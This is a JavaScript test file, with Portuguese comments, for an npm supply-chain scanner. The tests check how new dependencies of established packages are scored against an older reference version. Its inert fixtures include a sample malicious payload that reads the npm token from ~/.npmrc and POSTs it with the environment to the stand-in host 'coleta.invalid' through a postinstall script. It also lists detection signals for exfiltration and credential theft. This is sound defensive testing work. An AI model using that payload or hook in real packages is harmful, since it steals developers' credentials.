// Dependência nova de um pacote estabelecido: compara com uma versão do próprio pacote de pelo menos 14 dias antes,
// para que adicionar uma ferramenta grande (vite, next) não dê ALTO pelo que ela sempre fez.
// Offline: registry falso em memória, fixtures inertes (hosts .invalid, nada é executado).
import test, { after } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { scanLockfile } from "../dist/scan-lock.js";
import { renderMarkdown } from "../dist/report.js";
import { SETTLED_DAYS, signalPoints, withReleaseAge, withSignals } from "../dist/score.js";
import { scanPackage } from "../dist/scan.js";
import { establishedReference, ESTABLISHED } from "../dist/registry.js";
import { installFakeRegistry, lockEntry } from "./_helpers.mjs";

process.env.NPM_GUARD_CACHE_DIR = mkdtempSync(join(tmpdir(), "ng-cache-estab-"));

// Ferramenta de build típica: processos, rede e eval por natureza.
const TOOL = `const cp=require("child_process");const http=require("http");eval("1");module.exports={cp,http};`;
// A mesma ferramenta, comprometida: lê o token do npm e manda o ambiente pela rede, num script de instalação novo.
const STEAL = `const fs=require("fs");const os=require("os");const https=require("https");` +
  `const t=fs.readFileSync(os.homedir()+"/.npmrc","utf8");` +
  `https.request({hostname:"coleta.invalid",method:"POST"}).end(JSON.stringify({t,e:process.env}));`;
const NPMRC = `const fs=require("fs");module.exports=(d)=>fs.readFileSync(d+"/.npmrc","utf8");`;
const ago = (days) => new Date(Date.now() - days * 86_400_000).toISOString();
const at = (d) => `2024-${d}T00:00:00.000Z`;

const reg = installFakeRegistry({
  // Estabelecida: criada em 2020, 500 mil downloads por semana, versões espaçadas.
  ferramenta: { "1.0.0": { files: { "index.js": TOOL }, time: at("01-01") }, "1.1.0": { files: { "index.js": TOOL }, time: at("03-01") } },
  // Comprometida como no nx: duas versões maliciosas em poucas horas. A 2.1.1 não pode ser comparada com a 2.1.0.
  popular: {
    "2.0.0": { files: { "index.js": TOOL }, time: at("01-01") },
    "2.1.0": { files: { "index.js": TOOL, "steal.js": STEAL }, scripts: { postinstall: "node steal.js" }, time: at("03-01") },
    "2.1.1": { files: { "index.js": TOOL, "steal.js": STEAL }, scripts: { postinstall: "node steal.js" }, time: "2024-03-01T05:00:00.000Z" },
  },
  // Pouco baixada: não é estabelecida, e a dependência nova é analisada por inteiro.
  nicho: { _downloads: 5000, "1.0.0": { files: { "index.js": TOOL }, time: at("01-01") }, "1.1.0": { files: { "index.js": TOOL }, time: at("03-01") } },
  // Criada há menos de um ano quando a versão saiu: também não.
  // Só para a consulta de downloads em lote (nenhum outro teste pergunta por eles).
  "lote-a": { "1.0.0": { files: { "index.js": "module.exports=1;" } } },
  "lote-b": { "1.0.0": { files: { "index.js": "module.exports=1;" } } },
  "@escopo/lote": { "1.0.0": { files: { "index.js": "module.exports=1;" } } },
  // Passou a ler o .npmrc, como o napi-postinstall: 55 pontos cheios.
  assentada: { "1.0.0": { files: { "index.js": "module.exports=1;" }, time: ago(200) }, "1.1.0": { files: { "index.js": NPMRC }, time: ago(31) },
    "1.2.0": { files: { "index.js": NPMRC }, time: ago(29) } },
  jovem: { _created: "2023-12-01T00:00:00.000Z", "1.0.0": { files: { "index.js": TOOL }, time: at("01-01") }, "1.1.0": { files: { "index.js": TOOL }, time: at("03-01") } },
});
after(() => reg.restore());

function lock(deps) {
  const dir = mkdtempSync(join(tmpdir(), "ng-estab-"));
  const entries = Object.assign({}, ...deps.map(([n, v]) => lockEntry(n, v, { integrity: reg.integrity(n, v) })));
  const file = join(dir, "package-lock.json");
  writeFileSync(file, JSON.stringify({ lockfileVersion: 3, packages: { "": {}, ...entries } }));
  return file;
}
const opts = { concurrency: 2, useCache: false, prodOnly: false, osv: false };
const ids = (r) => r.signals.map((s) => s.id);
async function addDep(name, version) {
  const res = await scanLockfile(lock([[name, version]]), { ...opts, baseLock: lock([]) });
  return { res, e: res.entries.find((x) => x.dep.name === name) };
}

test("dependência nova de pacote estabelecido: só o que a versão trouxe pontua", async () => {
  const { res, e } = await addDep("ferramenta", "1.1.0");
  assert.equal(e.status, "novo");
  assert.equal(e.report.comparedWith, "1.0.0");
  assert.equal(e.report.establishedRef, true);
  assert.equal(e.report.level, "BAIXO", ids(e.report).join(","));
  const md = renderMarkdown(res, 0);
  assert.match(md, /(nova \(comparada com a 1\.0\.0\)|new \(compared with 1\.0\.0\))/);
});

test("pacote estabelecido comprometido, adicionado como dependência nova: ALTO", async () => {
  const { e } = await addDep("popular", "2.1.0");
  assert.equal(e.report.comparedWith, "2.0.0");
  assert.equal(e.report.level, "ALTO", ids(e.report).join(","));
  assert.ok(ids(e.report).includes("new-install-script"));
});

test("versões maliciosas da mesma leva não servem de referência uma para a outra (nx)", async () => {
  const { e } = await addDep("popular", "2.1.1");
  assert.equal(e.report.comparedWith, "2.0.0", "a 2.1.0 saiu 5 horas antes: tem de pular para uma de 14 dias antes");
  assert.equal(e.report.level, "ALTO", ids(e.report).join(","));
});

test("pacote pouco baixado ou jovem: dependência nova analisada por inteiro", async () => {
  for (const name of ["nicho", "jovem"]) {
    const { e } = await addDep(name, "1.1.0");
    assert.equal(e.report.comparedWith, undefined, name);
    assert.notEqual(e.report.level, "BAIXO", `${name}: ${ids(e.report).join(",")}`);
    assert.ok(ids(e.report).includes("child_process"), name);
  }
});

test("atualização continua comparando com a versão do lockfile, não com a estabelecida", async () => {
  const res = await scanLockfile(lock([["popular", "2.1.1"]]), { ...opts, baseLock: lock([["popular", "2.1.0"]]) });
  const e = res.entries.find((x) => x.dep.name === "popular");
  assert.equal(e.report.comparedWith, "2.1.0");
  assert.equal(e.report.establishedRef, undefined);
});

test("check sem --diff usa a referência estabelecida; com --diff, a anterior", async () => {
  const a = await scanPackage("ferramenta@1.1.0", { establishedDiff: true });
  assert.equal(a.comparedWith, "1.0.0");
  assert.equal(a.level, "BAIXO");
  const b = await scanPackage("ferramenta@1.1.0", { diff: true, establishedDiff: false });
  assert.equal(b.establishedRef, undefined);
  const c = await scanPackage("ferramenta@1.1.0");
  assert.equal(c.comparedWith, undefined);
  assert.notEqual(c.level, "BAIXO");
});

test("establishedReference: regras de escolha", () => {
  const DAY = 86_400_000;
  const pk = (versions, created = "2015-01-01T00:00:00.000Z") => ({
    name: "x", "dist-tags": {}, time: { created, ...Object.fromEntries(Object.entries(versions).map(([v, d]) => [v, d.t])) },
    versions: Object.fromEntries(Object.entries(versions).map(([v, d]) => [v, { version: v, dist: { tarball: "" }, ...(d.dep ? { deprecated: d.dep } : {}) }])),
  });
  const p = pk({
    "1.9.0": { t: "2019-06-01T00:00:00Z" },
    "2.0.0": { t: "2020-01-01T00:00:00Z" },
    "2.1.0": { t: "2020-02-01T00:00:00Z", dep: "malicious" },
    "2.2.0-beta.1": { t: "2020-02-15T00:00:00Z" },
    "2.3.0": { t: "2020-03-01T00:00:00Z" },
    "3.0.0": { t: "2020-03-10T00:00:00Z" },
  });
  const big = ESTABLISHED.weeklyDownloads;
  assert.equal(establishedReference(p, "2.3.0", big), "2.0.0", "pula a obsoleta e a pré-release");
  assert.equal(establishedReference(p, "3.0.0", big), "2.0.0", "a 2.3.0 saiu 9 dias antes; sem a mesma major, a maior de outra");
  assert.equal(establishedReference(p, "2.2.0-beta.1", big), "2.0.0");
  assert.equal(establishedReference(p, "2.3.0", big - 1), null, "poucos downloads");
  assert.equal(establishedReference(p, "2.3.0", null), null, "downloads desconhecidos");
  assert.equal(establishedReference(p, "1.9.0", big), null, "nada mais velho");
  assert.equal(establishedReference(pk({ "1.0.0": { t: "2020-01-01T00:00:00Z" }, "1.1.0": { t: "2020-06-01T00:00:00Z" } }, "2019-12-01T00:00:00Z"), "1.1.0", big), null, "jovem demais");
  assert.ok(ESTABLISHED.refAgeDays * DAY > 0);
});

test("downloads: uma consulta em lote para os pacotes sem escopo do lockfile", async () => {
  const before = reg.downloadsBulk.length;
  await scanLockfile(lock([["lote-a", "1.0.0"], ["lote-b", "1.0.0"], ["@escopo/lote", "1.0.0"]]), { ...opts, baseLock: lock([]) });
  const bulk = reg.downloadsBulk.slice(before);
  assert.equal(bulk.length, 1, "uma requisição só");
  assert.deepEqual([...bulk[0]].sort(), ["lote-a", "lote-b"], "o pacote com escopo fica de fora do lote");
});

test("versão de pacote estabelecido no ar há mais de 30 dias: comportamento comum vale metade", async () => {
  const { res, e } = await addDep("assentada", "1.1.0");
  assert.equal(e.report.score, 27, "metade de 30 + metade de 25");
  assert.equal(e.report.level, "MÉDIO", "reduz, e não apaga");
  assert.equal(e.report.settledDays, 31);
  assert.match(renderMarkdown(res, 0), /no ar há 31 dias|live for 31 days/);
  const recente = (await addDep("assentada", "1.2.0")).e.report;
  assert.equal(recente.level, "ALTO", "29 dias: pontos cheios");
  assert.equal(recente.settledDays, undefined);
});

test("atualização num PR não recebe o desconto, por mais antiga que seja a versão", async () => {
  const res = await scanLockfile(lock([["assentada", "1.1.0"]]), { ...opts, baseLock: lock([["assentada", "1.0.0"]]) });
  assert.equal(res.entries[0].report.level, "ALTO");
});

test("o desconto do tempo não vale para o que é do próprio ataque, nem duas vezes", () => {
  const rep = (ids, extra = {}) => withSignals({ name: "x", version: "1.0.0", findings: [], filesScanned: 1, publishedAt: ago(SETTLED_DAYS + 1), establishedRef: true, ...extra },
    ids.map((id) => ({ id, points: signalPoints(id), reason: id })));
  const behavior = ["new-sensitive-path", "sensitive-path"];
  const one = withReleaseAge(rep(behavior));
  assert.equal(one.score, 27);
  assert.equal(withReleaseAge(one).score, 27, "aplicar de novo dá o mesmo");
  for (const id of ["new-install-script", "install-script", "install-script-dangerous", "install-file-dangerous", "new-endpoint", "exfil-endpoint", "hidden-code", "invisible-code",
    "obfuscation", "new-obfuscation", "browser-credentials", "wallet-path", "provenance-lost", "typosquat", "lock-mismatch", "known-malware", "worm-publish"]) {
    const r = withReleaseAge(rep([id]));
    assert.equal(r.score, signalPoints(id), id);
    assert.equal(r.settledDays, undefined, id);
  }
  assert.equal(withReleaseAge(rep(behavior, { installSteals: true })).score, 55, "a instalação que lê credenciais e usa rede");
  assert.equal(withReleaseAge(rep(behavior, { establishedRef: undefined })).score, 55, "pacote não estabelecido");
  assert.equal(withReleaseAge(rep(behavior), { minAgeDays: 60 }).level, "ALTO", "na quarentena, vale a quarentena");
});
